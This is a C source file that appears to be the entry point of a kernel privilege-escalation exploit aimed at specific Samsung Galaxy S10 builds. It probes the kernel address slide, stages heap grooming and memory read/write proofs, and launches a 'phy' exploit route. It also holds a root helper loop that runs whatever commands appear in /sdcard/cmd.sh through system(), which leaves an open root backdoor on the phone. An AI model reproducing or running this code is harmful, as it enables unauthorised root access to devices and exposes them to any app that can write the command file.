#define _GNU_SOURCE
#include "util.h"
#include "koffsets.h"
#include "target.h"

#include <signal.h>
#include <sys/prctl.h>
#include <sys/wait.h>
#include <sys/stat.h>
#include <sys/syscall.h>
#include <sys/mman.h>

/* Native path is the supported Houdini exploit path. No embedded closed blob. */

int get_slide_from_tracefs(uint64_t *slide_out, int *ok_out);
int do_ashmem_open_probe(void);

static void usage(const char *argv0) {
    fprintf(stderr,
        "usage: %s phy 0 sx [--dry-run]\n"
        "       %s --check\n"
        "       %s --probe-slide\n"
        "       %s --probe-ashmem\n"
        "       %s --probe-cfg-rw\n"
        "       %s --probe-cfg-live\n"
        "       %s --probe-perf\n"
        "       %s --probe-page-candidate\n"
        "       %s --helper-only\n",
        argv0, argv0, argv0, argv0, argv0, argv0, argv0, argv0, argv0);
}

static const s10_target_t *select_target_or_die(void) {
    const s10_target_t *t = s10_select_target();
    if (!t) {
        fprintf(stderr, "[-] unsupported kernel (expected %s, %s, %s, or %s)\n",
                S10_KERNEL_RELEASE, S10J_KERNEL_RELEASE,
                S10U_KERNEL_RELEASE, S10E_KERNEL_RELEASE);
    }
    return t;
}

static const s10_target_t *select_s10_only_or_die(const char *what) {
    const s10_target_t *t = select_target_or_die();
    if (!t) return NULL;
    if (strcmp(t->build, S10_BUILD) != 0 &&
        strcmp(t->build, S10J_BUILD) != 0 &&
        strcmp(t->build, S10U_BUILD) != 0) {
        fprintf(stderr, "[-] %s is a legacy %s/%s/%s probe and is not ported to %s\n",
                what, S10_BUILD, S10J_BUILD, S10U_BUILD, t->build);
        return NULL;
    }
    return t;
}

static void root_helper_loop(void) {
    const char *root_ok = "/sdcard/root_ok";
    const char *cmd = "/sdcard/cmd.sh";
    const char *out = "/sdcard/cmd.out";
    const char *done = "/sdcard/cmd.done";

    write_text(root_ok, "READY\n");
    logx("[+] helper ready (%s)", root_ok);

    for (;;) {
        if (access(cmd, R_OK) != 0) {
            sleep_ms(100);
            continue;
        }
        char buf[4096];
        int fd = open(cmd, O_RDONLY | O_CLOEXEC);
        if (fd < 0) { sleep_ms(100); continue; }
        ssize_t n = read(fd, buf, sizeof(buf) - 1);
        close(fd);
        if (n < 0) { sleep_ms(100); continue; }
        buf[n] = 0;
        while (n > 0 && (buf[n - 1] == '\n' || buf[n - 1] == '\r')) buf[--n] = 0;
        logx("[*] cmd: %s", buf[0] ? buf : "(empty)");

        char shell_cmd[8192];
        snprintf(shell_cmd, sizeof(shell_cmd),
                 "(%s) > %s 2>&1; rc=$?; echo __RC__=$rc >> %s; mv -f %s %s",
                 buf[0] ? buf : "true", out, out, cmd, done);
        int rc = system(shell_cmd);
        logx("[*] cmd rc=%d", rc);
        sleep_ms(100);
    }
}

int main(int argc, char **argv) {
    setvbuf(stdout, NULL, _IONBF, 0);
    setvbuf(stderr, NULL, _IONBF, 0);

    if (argc == 2 && strcmp(argv[1], "--check") == 0) {
        const s10_target_t *t = s10_select_target();
        printf("supported=%s:%s,%s:%s,%s:%s,%s:%s\n",
               S10_MODEL, S10_BUILD, S10J_MODEL, S10J_BUILD,
               S10U_MODEL, S10U_BUILD, S10E_MODEL, S10E_BUILD);
        printf("model_target=%s\nbuild_target=%s\nkernel_target=%s\n",
               t ? t->model : "unsupported",
               t ? t->build : "unsupported",
               t ? t->kernel_release : "unsupported");
        printf("kernel_match=%s\n", t ? "yes" : "no");
        printf("uid=%ld euid=%ld pid=%ld\n", (long)getuid(), (long)geteuid(), (long)getpid());
        return 0;
    }

    if (argc == 2 && strcmp(argv[1], "--helper-only") == 0) {
        logx("[*] helper-only mode (no exploit)");
        root_helper_loop();
        return 0;
    }

    if (argc == 2 && strcmp(argv[1], "--probe-slide") == 0) {
        const s10_target_t *t = s10_select_target();
        uint64_t base = t ? t->link_text_base : LINK_STEXT;
        uint64_t slide = 0;
        int ok=0; int r = get_slide_from_tracefs(&slide, &ok);
        if (r == 0 && ok) {
            printf("slide=0x%llx runtime_text=0x%llx\n",
                   (unsigned long long)slide,
                   (unsigned long long)(base + slide));
            return 0;
        }
        printf("slide_probe=failed\n");
        return 1;
    }

    if (argc == 2 && strcmp(argv[1], "--probe-ashmem") == 0) {
        return do_ashmem_open_probe();
    }

    if (argc == 2 && strcmp(argv[1], "--probe-cfg-rw") == 0) {
        if (!select_target_or_die()) return 2;
        /* Offline encode probe: needs slide for address formatting only. */
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_cfg_encode_probe(uint64_t slide);
        return run_cfg_encode_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-cfg-live") == 0) {
        if (!select_target_or_die()) return 2;
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_cfg_name_live_probe(uint64_t slide);
        return run_cfg_name_live_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-perf") == 0) {
        if (!select_target_or_die()) return 2;
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_perf_leak_probe(uint64_t slide);
        return run_perf_leak_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-page-candidate") == 0) {
        if (!select_target_or_die()) return 2;
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_page_candidate_probe(uint64_t slide);
        return run_page_candidate_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-phy-candidate") == 0) {
        if (!select_target_or_die()) return 2;
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_phy_candidate_probe(uint64_t slide);
        return run_phy_candidate_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-perf-dump") == 0) {
        if (!select_target_or_die()) return 2;
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_perf_dump_probe(uint64_t slide);
        return run_perf_dump_probe(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--probe-s10-candidate-validate") == 0) {
        if (!select_target_or_die()) return 2;
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) {
            fprintf(stderr, "slide unavailable\n");
            return 1;
        }
        extern int run_s10_candidate_validate(uint64_t slide);
        return run_s10_candidate_validate(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--stage2-groom-setup-s10") == 0) {
        if (!select_s10_only_or_die("groom-setup")) return 2;
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) { fprintf(stderr,"slide unavailable\n"); return 1; }
        extern int run_stage2_groom_setup_probe_s10(uint64_t slide);
        return run_stage2_groom_setup_probe_s10(slide);
    }

    if (argc >= 2 && strcmp(argv[1], "--stage2-slowf-prep-s10") == 0) {
        if (!select_s10_only_or_die("slowf-prep")) return 2;
        int armed = (argc >= 3 && strcmp(argv[2], "--i-accept-reboot-risk") == 0);
        extern int run_s10_slowf_trigger_prep(int armed);
        return run_s10_slowf_trigger_prep(armed);
    }

    if (argc >= 2 && strcmp(argv[1], "--stage2-page-prep-s10") == 0) {
        if (!select_s10_only_or_die("page-prep")) return 2;
        uint64_t slide = 0; int ok = 0;
        int armed = (argc >= 3 && strcmp(argv[2], "--i-accept-reboot-risk") == 0);
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) { fprintf(stderr,"slide unavailable\n"); return 1; }
        extern int run_s10_native_page_prep(uint64_t slide, int armed, uint64_t *page_base_out);
        uint64_t pb=0; int r = run_s10_native_page_prep(slide, armed, &pb);
        printf("page_base=0x%llx rc=%d\n", (unsigned long long)pb, r);
        return r;
    }

    if (argc >= 2 && strcmp(argv[1], "--stage2-groom-scan-s10") == 0) {
        if (!select_s10_only_or_die("groom-scan")) return 2;
        uint64_t slide = 0; int ok = 0;
        int armed = (argc >= 3 && strcmp(argv[2], "--i-accept-reboot-risk") == 0);
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) { fprintf(stderr,"slide unavailable\n"); return 1; }
        extern int run_stage2_groom_scan_s10(uint64_t slide, int armed);
        return run_stage2_groom_scan_s10(slide, armed);
    }

    if (argc == 2 && strcmp(argv[1], "--stage2-groom-probe-s10") == 0) {
        if (!select_s10_only_or_die("groom-probe")) return 2;
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) { fprintf(stderr,"slide unavailable\n"); return 1; }
        extern int run_stage2_groom_probe_s10(uint64_t slide);
        return run_stage2_groom_probe_s10(slide);
    }

    if (argc == 2 && strcmp(argv[1], "--stage2-rw-proof-s10") == 0) {
        if (!select_s10_only_or_die("rw-proof")) return 2;
        uint64_t slide = 0; int ok = 0;
        if (get_slide_from_tracefs(&slide, &ok) != 0 || !ok) { fprintf(stderr,"slide unavailable\n"); return 1; }
        extern int run_stage2_rw_proof_s10(uint64_t slide);
        return run_stage2_rw_proof_s10(slide);
    }

    if (argc >= 4 && strcmp(argv[1], "phy") == 0 && strcmp(argv[3], "sx") == 0) {
        /* Native phy route for the exact S10/S10e builds. */
        const s10_target_t *tgt = select_target_or_die();
        if (!tgt) return 2;
        uint64_t slide=0; int ok=0;
        if(get_slide_from_tracefs(&slide,&ok)!=0 || !ok){ fprintf(stderr,"[-] slide probe failed\n"); return 2; }
        extern int run_s10_phy(uint64_t slide, const s10_target_t *tgt);
        return run_s10_phy(slide, tgt);
    }

    usage(argv[0]);
    return 2;
}
